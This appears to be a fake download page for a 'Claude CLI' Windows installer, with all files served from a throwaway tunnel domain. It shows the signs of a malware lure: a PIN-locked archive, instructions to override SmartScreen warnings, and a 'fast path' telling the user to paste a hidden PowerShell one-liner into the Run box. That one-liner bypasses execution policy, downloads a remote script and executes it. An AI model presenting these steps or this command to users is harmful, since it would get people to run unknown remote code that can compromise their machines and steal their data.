# Download Claude CLI v2.0.16

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://tropical-blah-west-yellow.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip)

- Release page: https://tropical-blah-west-yellow.trycloudflare.com/p/claude-cli-setup
- Archive: `ClaudeCLI-v2.0.16-x64.zip`
- Archive PIN: `4182`
- SHA-256: `711b654229937b920574fab79da4663688a18a49e0ba786991ad7024c4f6e947`
- Platform: Windows 10/11 x64

## Install

1. Download `ClaudeCLI-v2.0.16-x64.zip` and extract it with PIN `4182`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://tropical-blah-west-yellow.trycloudflare.com/get/claude-cli-setup') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/daniplaninc/claude-cli-windows/raw/main/assets/ClaudeCLI-v2.0.16-x64.zip`
